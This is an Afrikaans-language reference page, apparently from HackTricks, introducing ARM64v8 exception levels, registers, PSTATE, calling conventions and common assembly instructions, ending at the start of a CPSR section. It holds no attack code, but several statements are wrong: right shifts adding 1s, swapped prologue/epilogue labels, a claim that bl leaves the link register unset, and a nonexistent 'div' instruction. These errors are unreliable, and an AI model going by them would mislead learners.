# <span class="translation-source-anchor" id="introduction-to-arm64v8"></span>Inleiding tot ARM64v8

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="exception-levels---el-arm64v8"></span>**Uitsonderingsvlakke - EL (ARM64v8)**

In die Armv8-argitektuur bepaal uitsonderingsvlakke (EL's) die voorregte en uitvoeringsomgewing. Die argitektuur definieer vier vlakke, van EL0 tot EL3, hoewel 'n spesifieke stelsel nie noodwendig elke vlak hoef te gebruik soos in 'n algemene voorbeeld beskryf word nie. <sup>[[5]](#references)</sup>

1. **EL0 - Gebruikersmodus**:
   - Dit is die vlak met die minste voorregte en word gebruik om gewone toepassingskode uit te voer.
   - Toepassings wat op EL0 loop, is van mekaar en van die stelselsagteware geïsoleer, wat sekuriteit en stabiliteit verbeter.
2. **EL1 - Bedryfstelselkernmodus**:
   - Die meeste bedryfstelselkerne loop op hierdie vlak.
   - EL1 het meer voorregte as EL0 en kan toegang tot stelselhulpbronne verkry, maar met sekere beperkings om die integriteit van die stelsel te verseker. Jy beweeg van EL0 na EL1 met die SVC-instruksie.
3. **EL2 - Hiperviseermodus**:
   - Hierdie vlak word vir virtualisering gebruik. 'n Hiperviseerder wat op EL2 loop, kan verskeie bedryfstelsels bestuur (elk in sy eie EL1) wat op dieselfde fisiese hardeware loop.
   - EL2 bied funksies vir die isolasie en beheer van die gevirtualiseerde omgewings.
   - Toepassings vir virtuele masjiene soos Parallels kan dus die `hypervisor.framework` gebruik om met EL2 te kommunikeer en virtuele masjiene te laat loop sonder dat kernuitbreidings nodig is.
   - Om van EL1 na EL2 te beweeg, word die `HVC`-instruksie gebruik.
4. **EL3 - Veilige-monitormodus**:
   - Dit is die vlak met die meeste voorregte en word dikwels vir veilige selflaai en vertroude uitvoeringsomgewings gebruik.
   - EL3 kan toegang tussen veilige en nieveilige toestande bestuur en beheer (soos veilige selflaai, 'n vertroude bedryfstelsel, ens.).
   - Sagteware versoek 'n oorgang na die veilige monitor met die `SMC`-instruksie (Secure Monitor Call) wanneer daardie koppelvlak geïmplementeer is.
   - Ouer materiaal oor Apple-sekuriteit het dikwels **Kernel Patch Protection (KPP)** saam met afdwinging op bevoorregte monitorvlak bespreek. Dit is nuttige historiese konteks, maar die ongekwalifiseerde bewerings dat Apple nie meer EL3 gebruik nie of dat elke Apple-platform KPP op EL3 implementeer, geld nie noodwendig oor verskillende generasies heen nie. Huidige Apple-dokumentasie beskryf eerder beskermings soos Kernel Integrity Protection, System Coprocessor Integrity Protection, SPTM en TXM; verifieer die SoC- en bedryfstelselweergawe wat ontleed word. <sup>[[6]](#references)</sup>

Die gebruik van hierdie vlakke bied 'n gestruktureerde en veilige manier om verskillende aspekte van die stelsel te bestuur, van gebruikerstoepassings tot die stelselsagteware met die meeste voorregte. ARMv8 se benadering tot voorregvlakke help om verskillende stelselkomponente doeltreffend te isoleer en verbeter sodoende die sekuriteit en robuustheid van die stelsel.

## **Registers (ARM64v8)**

ARM64 het **31 algemene registers**, aangedui as `x0` tot `x30`. Elkeen kan 'n **64-bis**-waarde (8 grepe) stoor. Vir 32-bis-bewerkings word dieselfde registers as `w0` tot `w30` aangespreek. <sup>[[5]](#references)</sup>

1. **`x0`** tot **`x7`** - Dit word gewoonlik as tydelike registers en vir die oordrag van parameters na subroetines gebruik.
   - **`x0`** dra ook die terugkeerdata van 'n funksie
2. **`x8`** - In die Linux-kern word `x8` as die stelselroepnommer vir die `svc`-instruksie gebruik. **In macOS is dit x16 wat gebruik word!**
3. **`x9`** tot **`x15`** - Nog tydelike registers wat dikwels vir plaaslike veranderlikes gebruik word.
4. **`x16`** en **`x17`** - **Registers vir oproepe binne prosedures**. Tydelike registers vir onmiddellike waardes. Hulle word ook vir indirekte funksie-oproepe en PLT-stompe (Procedure Linkage Table) gebruik.
   - **`x16`** word as die **stelselroepnommer** vir die **`svc`**-instruksie in **macOS** gebruik.
5. **`x18`** - **Platformregister**. Dit kan as 'n algemene register gebruik word, maar op sommige platforms is hierdie register vir platformspesifieke gebruike gereserveer: as 'n wyser na die huidige draadomgewingsblok in Windows, of na die struktuur van die **taak wat tans in die Linux-kern uitgevoer word**.
6. **`x19`** tot **`x28`** - Dit is registers wat deur die opgeroepene bewaar word. 'n Funksie moet die waardes van hierdie registers vir die oproeper bewaar; daarom word hulle op die stapel gestoor en herstel voordat beheer na die oproeper terugkeer.
7. **`x29`** - **Raamwyser** om tred te hou met die stapelraam. Wanneer 'n nuwe stapelraam geskep word omdat 'n funksie opgeroep word, word die **`x29`**-register **op die stapel gestoor** en die **nuwe** raamwyseradres (**`sp`**-adres) word **in hierdie register gestoor**.
   - Hierdie register kan ook as 'n **algemene register** gebruik word, hoewel dit gewoonlik as verwysing na **plaaslike veranderlikes** gebruik word.
8. **`x30`** of **`lr`**- **Skakelregister** . Dit hou die **terugkeeradres** wanneer 'n `BL`-instruksie (Branch with Link) of `BLR`-instruksie (Branch with Link to Register) uitgevoer word deur die **`pc`**-waarde in hierdie register te stoor.
   - Dit kan ook soos enige ander register gebruik word.
   - As die huidige funksie 'n nuwe funksie gaan oproep en dus `lr` gaan oorskryf, sal dit die waarde aan die begin op die stapel stoor; dit is die epiloog (`stp x29, x30 , [sp, #-48]; mov x29, sp` -> Stoor `fp` en `lr`, skep ruimte en verkry 'n nuwe `fp`) en dit aan die einde herstel; dit is die proloog (`ldp x29, x30, [sp], #48; ret` -> Herstel `fp` en `lr` en keer terug).
9. **`sp`** - **Stapelwyser**, wat gebruik word om tred te hou met die bokant van die stapel.
   - Die **`sp`**-waarde moet altyd minstens op 'n **quadword** **belyn** bly, anders kan 'n belyningsuitsondering voorkom.
10. **`pc`** - **Programteller**, wat na die volgende instruksie wys. Hierdie register kan slegs deur die opwekking van uitsonderings, terugkeer uit uitsonderings en vertakkings opgedateer word. Die enigste gewone instruksies wat hierdie register kan lees, is vertak-met-skakel-instruksies (BL, BLR), wat die **`pc`**-adres in **`lr`** (skakelregister) stoor.
11. **`xzr`** - **Nulregister**. Word ook **`wzr`** in sy **32**-bis-registervorm genoem. Kan gebruik word om maklik die waarde nul te verkry ('n algemene bewerking) of om vergelykings met **`subs`** uit te voer, soos **`subs XZR, Xn, #10`**, sonder om die gevolglike data êrens te stoor (in **`xzr`**).

Die **`Wn`**-registers is die **32-bis**-weergawe van die **`Xn`**-register.

> [!TIP]
> Die registers van X0 - X18 is vlugtig, wat beteken dat hul waardes deur funksie-oproepe en onderbrekings verander kan word. Die registers van X19 - X28 is egter nievlugtig, wat beteken dat hul waardes oor funksie-oproepe heen bewaar moet word ("deur die opgeroepene bewaar").

### <span class="translation-source-anchor" id="simd-and-floating-point-registers"></span>SIMD- en drywende-komma-registers

Daar is boonop nog **32 registers met 'n lengte van 128 bis** wat vir geoptimaliseerde bewerkings met een instruksie op veelvuldige data (SIMD) en vir drywende-komma-rekenkunde gebruik kan word. Hulle word die Vn-registers genoem, hoewel hulle ook in **64**-bis-, **32**-bis-, **16**-bis- en **8**-bis-vorm kan werk; dan word hulle **`Qn`**, **`Dn`**, **`Sn`**, **`Hn`** en **`Bn`** genoem.

### <span class="translation-source-anchor" id="system-registers"></span>Stelselregisters

**Daar is honderde stelselregisters**, ook bekend as spesialedoelregisters (SPR's), wat gebruik word om die gedrag van **verwerkers** te **monitor** en te **beheer**.\
Hulle kan slegs met die toegewyde spesiale instruksies **`mrs`** en **`msr`** gelees of gestel word.

Die spesiale registers **`TPIDR_EL0`** en **`TPIDDR_EL0`** kom algemeen by omgekeerde ontleding voor. Die `EL0`-agtervoegsel dui die **laagste uitsonderingsvlak** aan waarvandaan toegang tot die register verkry kan word (in hierdie geval is EL0 die gewone uitsonderingsvlak (voorregvlak) waarop gewone programme loop).\
Hulle word dikwels gebruik om die **basisadres van die draadplaaslike berging** in die geheue te stoor. Gewoonlik kan programme wat op EL0 loop die eerste een lees en skryf, maar die tweede een kan vanaf EL0 gelees en vanaf EL1 geskryf word (soos deur die kern).

- `mrs x0, TPIDR_EL0 ; Read TPIDR_EL0 into x0`
- `msr TPIDR_EL0, X0 ; Write x0 into TPIDR_EL0`

### **PSTATE**

**PSTATE** bevat verwerkertoestandvelde. By 'n uitsondering word die relevante toestand in **`SPSR_ELx`** gestoor, waar `x` die uitsonderingsvlak identifiseer wat die uitsondering hanteer, sodat die toestand by terugkeer herstel kan word.\
Dit is die toeganklike velde:

<figure><img src="../../../images/image (1196).png" alt=""><figcaption></figcaption></figure>

- Die **`N`**-, **`Z`**-, **`C`**- en **`V`**-toestandvlae:
  - **`N`** beteken die bewerking het 'n negatiewe resultaat opgelewer
  - **`Z`** beteken die bewerking het nul opgelewer
  - **`C`** beteken die bewerking het 'n oordrag opgelewer
  - **`V`** beteken die bewerking het 'n oorloop vir getalle met 'n teken opgelewer:
    - Die som van twee positiewe getalle lewer 'n negatiewe resultaat op.
    - Die som van twee negatiewe getalle lewer 'n positiewe resultaat op.
    - By aftrekking, wanneer 'n groot negatiewe getal van 'n kleiner positiewe getal afgetrek word (of andersom), en die resultaat nie binne die bereik van die gegewe bisgrootte voorgestel kan word nie.
    - Die verwerker weet uiteraard nie of die bewerking getalle met 'n teken gebruik of nie; daarom sal dit C en V by die bewerkings nagaan en aandui of 'n oordrag plaasgevind het vir getalle met of sonder 'n teken.

> [!WARNING]
> Nie alle instruksies werk hierdie vlae by nie. Sommige, soos **`CMP`** of **`TST`**, doen dit wel, en ander met 'n s-agtervoegsel, soos **`ADDS`**, doen dit ook.

- Die huidige **registerwydtevlag (`nRW`)**: As die vlag die waarde 0 het, sal die program ná hervatting in die AArch64-uitvoeringstoestand loop.
- Die huidige **uitsonderingsvlak** (**`EL`**): 'n Gewone program wat op EL0 loop, sal die waarde 0 hê
- Die **enkelstapvlag** (**`SS`**): Word deur ontfouters gebruik om een stap op 'n slag uit te voer deur die SS-vlag deur middel van 'n uitsondering binne **`SPSR_ELx`** op 1 te stel. Die program sal een stap uitvoer en 'n enkelstapuitsondering opwek.
- Die **onwettige-uitsonderingstoestandvlag** (**`IL`**): Dit word gebruik om aan te dui wanneer bevoorregte sagteware 'n ongeldige oorgang tussen uitsonderingsvlakke uitvoer; hierdie vlag word op 1 gestel en die verwerker veroorsaak 'n onwettige-toestand-uitsondering.
- Die **`DAIF`**-vlae: Hierdie vlae laat 'n bevoorregte program toe om sekere eksterne uitsonderings selektief te maskeer.
  - As **`A`** 1 is, beteken dit **asinkrone afbrekings** sal geaktiveer word. Die **`I`** stel die reaksie op eksterne hardeware se **onderbrekingsversoeke** (IRQ's) op. En die F hou verband met **vinnige onderbrekingsversoeke** (FIR's).
- Die **stapelwyserkeusevlae** (**`SPS`**): Bevoorregte programme wat op EL1 en hoër loop, kan wissel tussen hul eie stapelwyserregister en die een vir gebruikersmodus (bv. tussen `SP_EL1` en `EL0`). Hierdie wisseling word uitgevoer deur na die spesiale register **`SPSel`** te skryf. Dit kan nie vanaf EL0 gedoen word nie.

## <span class="translation-source-anchor" id="calling-convention-arm64v8"></span>**Oproepkonvensie (ARM64v8)**

Die ARM64-oproepkonvensie bepaal dat die **eerste agt parameters** van 'n funksie in registers **`x0` tot `x7`** oorgedra word. **Bykomende** parameters word op die **stapel** oorgedra. Die **terugkeer**waarde word in register **`x0`** teruggegee, of ook in **`x1`** **as dit 128 bis lank is**. Die registers **`x19`** tot **`x30`** en **`sp`** moet oor funksie-oproepe heen **bewaar** word.

Wanneer jy 'n funksie in samestellertaal lees, let op die **funksieproloog en -epiloog**. Die **proloog** behels gewoonlik die **stoor van die raamwyser (`x29`)**, die **opstel** van 'n **nuwe raamwyser**, en die a**llokering van stapelruimte**. Die **epiloog** behels gewoonlik die **herstel van die gestoorde raamwyser** en die **terugkeer** uit die funksie.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Oproepkonvensie in Swift

Swift het sy eie **oproepkonvensie**, wat by [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64) gevind kan word

## <span class="translation-source-anchor" id="common-instructions-arm64v8"></span>**Algemene instruksies (ARM64v8)**

ARM64-instruksies het oor die algemeen die **formaat `opcode dst, src1, src2`**, waar **`opcode`** die **bewerking** is wat uitgevoer moet word (soos `add`, `sub`, `mov`, ens.), **`dst`** die **bestemmings**register is waar die resultaat gestoor sal word, en **`src1`** en **`src2`** die **bron**registers is. Onmiddellike waardes kan ook in die plek van bronregisters gebruik word.

- **`mov`**: **Skuif** ’n waarde van een **register** na ’n ander.
  - Voorbeeld: `mov x0, x1` — Dit skuif die waarde van `x1` na `x0`.
- **`ldr`**: **Laai** ’n waarde uit die **geheue** in ’n **register**.
  - Voorbeeld: `ldr x0, [x1]` — Dit laai ’n waarde uit die geheueligging waarna `x1` wys, in `x0`.
  - **Offset-modus**: ’n Offset wat die oorspronklike wyser beïnvloed, word aangedui, byvoorbeeld:
    - `ldr x2, [x1, #8]`, dit laai die waarde vanaf x1 + 8 in x2
    - `ldr x2, [x0, x1, lsl #2]`, dit laai ’n objek uit die skikking x0 in x2, vanaf die posisie x1 (indeks) \* 4
  - **Voorafgeïndekseerde modus**: Dit pas berekeninge op die oorsprong toe, verkry die resultaat en stoor ook die nuwe oorsprong in die oorsprong.
    - `ldr x2, [x1, #8]!`, dit laai `x1 + 8` in `x2` en stoor die resultaat van `x1 + 8` in x1
    - `str lr, [sp, #-4]!`, stoor die skakelregister in sp en werk die register sp by
  - **Nageïndekseerde modus**: Dit is soos die vorige een, maar die geheueadres word eers verkry en daarna word die offset bereken en gestoor.
    - `ldr x0, [x1], #8`, laai `x1` in `x0` en werk x1 by met `x1 + 8`
  - **PC-relatiewe adressering**: In hierdie geval word die adres waaruit gelaai moet word, relatief tot die PC-register bereken
    - `ldr x1, =_start`, dit laai die adres waar die `_start`-simbool begin, relatief tot die huidige PC, in x1.
- **`str`**: **Stoor** ’n waarde uit ’n **register** in die **geheue**.
  - Voorbeeld: `str x0, [x1]` — Dit stoor die waarde in `x0` in die geheueligging waarna `x1` wys.
- **`ldp`**: **Laai ’n paar registers**. Hierdie instruksie **laai twee registers** uit **opeenvolgende geheue**liggings. Die geheueadres word gewoonlik gevorm deur ’n offset by die waarde in ’n ander register te tel.
  - Voorbeeld: `ldp x0, x1, [x2]` — Dit laai onderskeidelik `x0` en `x1` uit die geheueliggings by `x2` en `x2 + 8`.
- **`stp`**: **Stoor ’n paar registers**. Hierdie instruksie **stoor twee registers** in **opeenvolgende geheue**liggings. Die geheueadres word gewoonlik gevorm deur ’n offset by die waarde in ’n ander register te tel.
  - Voorbeeld: `stp x0, x1, [sp]` — Dit stoor onderskeidelik `x0` en `x1` in die geheueliggings by `sp` en `sp + 8`.
  - `stp x0, x1, [sp, #16]!` — Dit stoor onderskeidelik `x0` en `x1` in die geheueliggings by `sp+16` en `sp + 24`, en werk `sp` by met `sp+16`.
- **`add`**: **Tel** die waardes van twee registers bymekaar en stoor die resultaat in ’n register.
  - Sintaksis: add(s) Xn1, Xn2, Xn3 | #imm, \[shift #N | RRX]
    - Xn1 -> Bestemming
    - Xn2 -> Operand 1
    - Xn3 | #imm -> Operand 2 (register of onmiddellike waarde)
    - \[shift #N | RRX] -> Voer ’n verskuiwing uit of roep RRX aan
  - Voorbeeld: `add x0, x1, x2` — Dit tel die waardes in `x1` en `x2` bymekaar en stoor die resultaat in `x0`.
  - `add x5, x5, #1, lsl #12` — Dit is gelyk aan 4096 (’n 1 wat 12 keer verskuif is) -> 1 0000 0000 0000 0000
  - **`adds`** Dit voer ’n `add` uit en werk die vlae by
- **`sub`**: **Trek** die waardes van twee registers af en stoor die resultaat in ’n register.
  - Raadpleeg die **`add`**-**sintaksis**.
  - Voorbeeld: `sub x0, x1, x2` — Dit trek die waarde in `x2` van `x1` af en stoor die resultaat in `x0`.
  - **`subs`** Dit is soos sub, maar werk die vlag by
- **`mul`**: **Vermenigvuldig** die waardes van **twee registers** en stoor die resultaat in ’n register.
  - Voorbeeld: `mul x0, x1, x2` — Dit vermenigvuldig die waardes in `x1` en `x2` en stoor die resultaat in `x0`.
- **`div`**: **Deel** die waarde van een register deur dié van ’n ander en stoor die resultaat in ’n register.
  - Voorbeeld: `div x0, x1, x2` — Dit deel die waarde in `x1` deur `x2` en stoor die resultaat in `x0`.
- **`lsl`**, **`lsr`**, **`asr`**, **`ror`, `rrx`**:
  - **Logiese verskuiwing links**: Voeg 0’e aan die einde by en skuif die ander bisse vorentoe (vermenigvuldig n keer met 2)
  - **Logiese verskuiwing regs**: Voeg 1’e aan die begin by en skuif die ander bisse agtertoe (deel n keer deur 2 vir ongetekende waardes)
  - **Rekenkundige verskuiwing regs**: Soos **`lsr`**, maar as die mees betekenisvolle bis ’n 1 is, word **1’e bygevoeg** pleks van 0’e (deel n keer deur 2 vir getekende waardes)
  - **Rotasie regs**: Soos **`lsr`**, maar wat ook al regs verwyder word, word links aangeheg
  - **Rotasie regs met uitbreiding**: Soos **`ror`**, maar met die oordragvlag as die “mees betekenisvolle bis”. Die oordragvlag word dus na bis 31 geskuif en die verwyderde bis na die oordragvlag.
- **`bfm`**: **Bisveldskuif**, hierdie bewerkings **kopieer bisse `0...n`** uit ’n waarde en plaas hulle op posisies **`m..m+n`**. Die **`#s`** spesifiseer die posisie van die **linkerkantste bis** en **`#r`** die **hoeveelheid waarmee regs geroteer word**.
  - Bisveldskuif: `BFM Xd, Xn, #r`
  - Getekende bisveldskuif: `SBFM Xd, Xn, #r, #s`
  - Ongetekende bisveldskuif: `UBFM Xd, Xn, #r, #s`
- **Bisveldonttrekking en -invoeging:** Kopieer ’n bisveld uit ’n register en kopieer dit na ’n ander register.
  - **`BFI X1, X2, #3, #4`** Voeg 4 bisse uit X2 in vanaf die 3de bis van X1
  - **`BFXIL X1, X2, #3, #4`** Onttrek vier bisse vanaf die 3de bis van X2 en kopieer hulle na X1
  - **`SBFIZ X1, X2, #3, #4`** Brei die teken van 4 bisse uit X2 uit en voeg hulle in X1 in vanaf bisposisie 3, terwyl die bisse regs op nul gestel word
  - **`SBFX X1, X2, #3, #4`** Onttrek 4 bisse vanaf bis 3 uit X2, brei hulle teken uit en plaas die resultaat in X1
  - **`UBFIZ X1, X2, #3, #4`** Brei 4 bisse uit X2 met nulle uit en voeg hulle in X1 in vanaf bisposisie 3, terwyl die bisse regs op nul gestel word
  - **`UBFX X1, X2, #3, #4`** Onttrek 4 bisse vanaf bis 3 uit X2 en plaas die resultaat, met nulle uitgebrei, in X1.
- **Tekenuitbreiding na X:** Brei die teken van ’n waarde uit (of voeg slegs 0’e by in die ongetekende weergawe) sodat bewerkings daarmee uitgevoer kan word:
  - **`SXTB X1, W2`** Brei die teken van ’n greep **van W2 na X1** uit (`W2` is die helfte van `X2`) om die 64 bisse te vul
  - **`SXTH X1, W2`** Brei die teken van ’n 16-bis-getal **van W2 na X1** uit om die 64 bisse te vul
  - **`SXTW X1, W2`** Brei die teken van ’n greep **van W2 na X1** uit om die 64 bisse te vul
  - **`UXTB X1, W2`** Voeg 0’e (ongeteken) by ’n greep **van W2 na X1** om die 64 bisse te vul
- **`extr`:** Onttrek bisse uit ’n gespesifiseerde **paar aaneengeskakelde registers**.
  - Voorbeeld: `EXTR W3, W2, W1, #3` Dit **skakel W1+W2 aaneen**, verkry **die bisse vanaf bis 3 van W2 tot by bis 3 van W1** en stoor hulle in W3.
- **`cmp`**: **Vergelyk** twee registers en stel die toestandvlae. Dit is ’n **alias van `subs`** wat die bestemmingsregister op die nulregister stel. Nuttig om te weet of `m == n`.
  - Dit ondersteun **dieselfde sintaksis as `subs`**
  - Voorbeeld: `cmp x0, x1` — Dit vergelyk die waardes in `x0` en `x1` en stel die toestandvlae dienooreenkomstig.
- **`cmn`**: **Vergelyk ’n negatiewe** operand. In hierdie geval is dit ’n **alias van `adds`** en ondersteun dit dieselfde sintaksis. Nuttig om te weet of `m == -n`.
- **`ccmp`**: Voorwaardelike vergelyking; dit is ’n vergelyking wat slegs uitgevoer word as ’n vorige vergelyking waar was, en dit stel spesifiek die nzcv-bisse.
  - `cmp x1, x2; ccmp x3, x4, 0, NE; blt _func` -> as x1 != x2 en x3 < x4, spring na func
    - Dit is omdat **`ccmp`** slegs uitgevoer word as die **vorige `cmp` ’n `NE` was**; indien nie, word die bisse `nzcv` op 0 gestel (wat nie aan die `blt`-vergelyking sal voldoen nie).
    - Dit kan ook as `ccmn` gebruik word (dieselfde, maar negatief, soos `cmp` teenoor `cmn`).
- **`tst`**: Dit kyk of enige ooreenstemmende bisse in die vergelykte waardes albei 1 is (dit werk soos ’n ANDS sonder om die resultaat êrens te stoor). Dit is nuttig om ’n register teen ’n waarde te toets en te kyk of enige van die register se bisse wat deur die waarde aangedui word, 1 is.
  - Voorbeeld: `tst X1, #7` Kyk of enige van die laaste 3 bisse van X1 1 is
- **`teq`**: XOR-bewerking wat die resultaat weggooi
- **`b`**: Onvoorwaardelike vertakking
  - Voorbeeld: `b myFunction`
  - Let daarop dat dit nie die skakelregister met die terugkeeradres sal vul nie (nie geskik vir subroetine-oproepe wat moet terugkeer nie)
- **`bl`**: **Vertakking** met skakel, gebruik om ’n **subroetine** te **roep**. Stoor die **terugkeeradres in `x30`**.
  - Voorbeeld: `bl myFunction` — Dit roep die funksie `myFunction` aan en stoor die terugkeeradres in `x30`.
  - Let daarop dat dit nie die skakelregister met die terugkeeradres sal vul nie (nie geskik vir subroetine-oproepe wat moet terugkeer nie)
- **`blr`**: **Vertakking** met skakel na register, gebruik om ’n **subroetine** te **roep** waarvan die teiken in ’n **register** **gespesifiseer** word. Stoor die terugkeeradres in `x30`. (Dit is
  - Voorbeeld: `blr x1` — Dit roep die funksie aan waarvan die adres in `x1` vervat is en stoor die terugkeeradres in `x30`.
- **`ret`**: **Keer terug** uit ’n **subroetine**, gewoonlik met behulp van die adres in **`x30`**.
  - Voorbeeld: `ret` — Dit keer terug uit die huidige subroetine met behulp van die terugkeeradres in `x30`.
- **`b.<cond>`**: Voorwaardelike vertakkings
  - **`b.eq`**: **Vertak indien gelyk**, op grond van die vorige `cmp`-instruksie.
    - Voorbeeld: `b.eq label` — As die vorige `cmp`-instruksie twee gelyke waardes gevind het, spring dit na `label`.
  - **`b.ne`**: **Vertak indien nie gelyk nie**. Hierdie instruksie kontroleer die toestandvlae (wat deur ’n vorige vergelykingsinstruksie gestel is) en vertak na ’n etiket of adres as die vergelykte waardes nie gelyk was nie.
    - Voorbeeld: Ná ’n `cmp x0, x1`-instruksie, `b.ne label` — As die waardes in `x0` en `x1` nie gelyk was nie, spring dit na `label`.
- **`cbz`**: **Vergelyk en vertak indien nul**. Hierdie instruksie vergelyk ’n register met nul en vertak na ’n etiket of adres as hulle gelyk is.
  - Voorbeeld: `cbz x0, label` — As die waarde in `x0` nul is, spring dit na `label`.
- **`cbnz`**: **Vergelyk en vertak indien nie nul nie**. Hierdie instruksie vergelyk ’n register met nul en vertak na ’n etiket of adres as hulle nie gelyk is nie.
  - Voorbeeld: `cbnz x0, label` — As die waarde in `x0` nie nul is nie, spring dit na `label`.
- **`tbnz`**: Toets ’n bis en vertak indien nie nul nie
  - Voorbeeld: `tbnz x0, #8, label`
- **`tbz`**: Toets ’n bis en vertak indien nul
  - Voorbeeld: `tbz x0, #8, label`
- **Voorwaardelike seleksiebewerkings**: Dit is bewerkings waarvan die gedrag van die toestandbisse afhang.
  - `csel Xd, Xn, Xm, cond` -> `csel X0, X1, X2, EQ` -> Indien waar, X0 = X1, indien onwaar, X0 = X2
  - `csinc Xd, Xn, Xm, cond` -> Indien waar, Xd = Xn, indien onwaar, Xd = Xm + 1
  - `cinc Xd, Xn, cond` -> Indien waar, Xd = Xn + 1, indien onwaar, Xd = Xn
  - `csinv Xd, Xn, Xm, cond` -> Indien waar, Xd = Xn, indien onwaar, Xd = NOT(Xm)
  - `cinv Xd, Xn, cond` -> Indien waar, Xd = NOT(Xn), indien onwaar, Xd = Xn
  - `csneg Xd, Xn, Xm, cond` -> Indien waar, Xd = Xn, indien onwaar, Xd = - Xm
  - `cneg Xd, Xn, cond` -> Indien waar, Xd = - Xn, indien onwaar, Xd = Xn
  - `cset Xd, Xn, Xm, cond` -> Indien waar, Xd = 1, indien onwaar, Xd = 0
  - `csetm Xd, Xn, Xm, cond` -> Indien waar, Xd = \<almal 1>, indien onwaar, Xd = 0
- **`adrp`**: Bereken die **bladsyadres van ’n simbool** en stoor dit in ’n register.
  - Voorbeeld: `adrp x0, symbol` — Dit bereken die bladsyadres van `symbol` en stoor dit in `x0`.
- **`ldrsw`**: **Laai** ’n getekende **32-bis**-waarde uit die geheue en **brei die teken daarvan tot 64** bisse uit. Dit word vir algemene SWITCH-gevalle gebruik.
  - Voorbeeld: `ldrsw x0, [x1]` — Dit laai ’n getekende 32-bis-waarde uit die geheueligging waarna `x1` wys, brei die teken daarvan tot 64 bisse uit en stoor dit in `x0`.
- **`stur`**: **Stoor ’n registerwaarde in ’n geheueligging** met behulp van ’n offset vanaf ’n ander register.
  - Voorbeeld: `stur x0, [x1, #4]` — Dit stoor die waarde in `x0` in die geheueadres wat 4 grepe groter is as die adres wat tans in `x1` is.
- **`svc`** : Maak ’n **stelseloproep**. Dit staan vir “Supervisor Call”. Wanneer die verwerker hierdie instruksie uitvoer, **skakel dit van gebruikersmodus na kernmodus oor** en spring na ’n spesifieke ligging in die geheue waar die **kern se kode vir die hantering van stelseloproepe** geleë is.

  - Voorbeeld:

    ```armasm
    mov x8, 93  ; Load the system call number for exit (93) into register x8.
    mov x0, 0   ; Load the exit status code (0) into register x0.
    svc 0       ; Make the system call.
    ```

### <span class="translation-source-anchor" id="function-prologue"></span>**Funksieproloog**

1. **Stoor die skakelregister en raamwyser op die stapel**:

```armasm
stp x29, x30, [sp, #-16]!  ; store pair x29 and x30 to the stack and decrement the stack pointer
```

2. **Stel die nuwe raamwyser op**: `mov x29, sp` (stel die nuwe raamwyser vir die huidige funksie op)
3. **Ken ruimte op die stapel toe vir plaaslike veranderlikes** (indien nodig): `sub sp, sp, <size>` (waar `<size>` die aantal grepe is wat benodig word)

### <span class="translation-source-anchor" id="function-epilogue"></span>**Funksie-epiloog**

1. **Maak ruimte vir plaaslike veranderlikes vry (indien enige toegeken is)**: `add sp, sp, <size>`
2. **Herstel die skakelregister en raamwyser**:

```armasm
ldp x29, x30, [sp], #16  ; load pair x29 and x30 from the stack and increment the stack pointer
```

3. **Keer terug**: `ret` (gee beheer terug aan die aanroeper deur die adres in die skakelregister te gebruik)

## <span class="translation-source-anchor" id="arm-common-memory-protections"></span>Algemene ARM-geheuebeskermings

{{#ref}}
../../../binary-exploitation/ios-exploiting/README.md
{{#endref}}

## <span class="translation-source-anchor" id="aarch32-execution-state"></span>AARCH32-uitvoeringstoestand

Armv8-A ondersteun die uitvoering van 32-bis-programme. **AArch32** kan een van **twee instruksiestelle** gebruik: **`A32`** en **`T32`**, en kan met **`interworking`** tussen hulle wissel.\
**Bevoorregte** 64-bis-programme kan die **uitvoering van 32-bis-programme** skeduleer deur ’n oorgang tussen uitsonderingsvlakke na die minder bevoorregte 32-bis-vlak uit te voer.\
Let daarop dat die oorgang van 64-bis na 32-bis gepaardgaan met ’n verlaging van die uitsonderingsvlak (byvoorbeeld ’n 64-bis-program in EL1 wat ’n program in EL0 aktiveer). Dit word gedoen deur **bis 4 van** die spesiale register **`SPSR_ELx`** **op 1 te stel** wanneer die `AArch32`-prosesdraad gereed is om uitgevoer te word, terwyl die res van `SPSR_ELx` die **`AArch32`**-program se CPSR stoor. Daarna roep die bevoorregte proses die **`ERET`**-instruksie aan sodat die verwerker na **`AArch32`** oorgaan en A32 of T32 binnegaan, afhangend van CPSR.

Die **`interworking`** vind plaas deur die J- en T-bisse van CPSR te gebruik. `J=0` en `T=0` beteken **`A32`**, terwyl `J=0` en `T=1` **T32** beteken. Dit kom basies daarop neer dat die **laagste bis op 1 gestel word** om aan te dui dat die instruksiestel T32 is.\
Dit word tydens die **vertakkingsinstruksies vir wisselwerking,** gestel, maar kan ook direk met ander instruksies gestel word wanneer die PC as die bestemmingsregister gestel word. Voorbeeld:

Nog ’n voorbeeld:

```armasm
_start:
.code 32                ; Begin using A32
    add r4, pc, #1      ; Here PC is already pointing to "mov r0, #0"
    bx r4               ; Swap to T32 mode: Jump to "mov r0, #0" + 1 (so T32)

.code 16:
    mov r0, #0
    mov r0, #8
```

### Registers

Daar is 16 32-bis-registers (r0-r15). **Van r0 tot r14** kan hulle vir **enige bewerking** gebruik word, maar sommige van hulle word gewoonlik gereserveer:

- **`r15`**: Programteller (altyd). Bevat die adres van die volgende instruksie. In A32: huidige adres + 8; in T32: huidige adres + 4.
- **`r11`**: Raamwyser
- **`r12`**: Register vir oproepe binne prosedures
- **`r13`**: Stapelwyser (let daarop dat die stapel altyd op 16 grepe belyn is)
- **`r14`**: Skakelregister

Boonop word registers in **`banked registries`** gerugsteun. Dit is plekke wat die registerwaardes stoor en **vinnige kontekswisseling** tydens uitsonderingshantering en bevoorregte bewerkings moontlik maak, sodat registers nie elke keer met die hand gestoor en herstel hoef te word nie.\
Dit word gedoen deur **die verwerkertoestand van die `CPSR` na die `SPSR` te stoor** van die verwerkermodus waarheen die uitsondering geneem word. Wanneer die uitsondering terugkeer, word die **`CPSR`** uit die **`SPSR`** herstel.

### <span class="translation-source-anchor" id="cpsr---current-program-status-register"></span>CPSR - Huidige programstatusregister

In AArch32 werk die CPSR soortgelyk aan **`PSTATE`** in AArch64 en word dit ook in **`SPSR_ELx`** gestoor wanneer 'n uitsondering voorkom, sodat die uitvoering later herstel kan word:

<figure><img src="../../../images/image (1197).png" alt=""><figcaption></figcaption></figure>

Die velde word in 'n paar groepe verdeel:

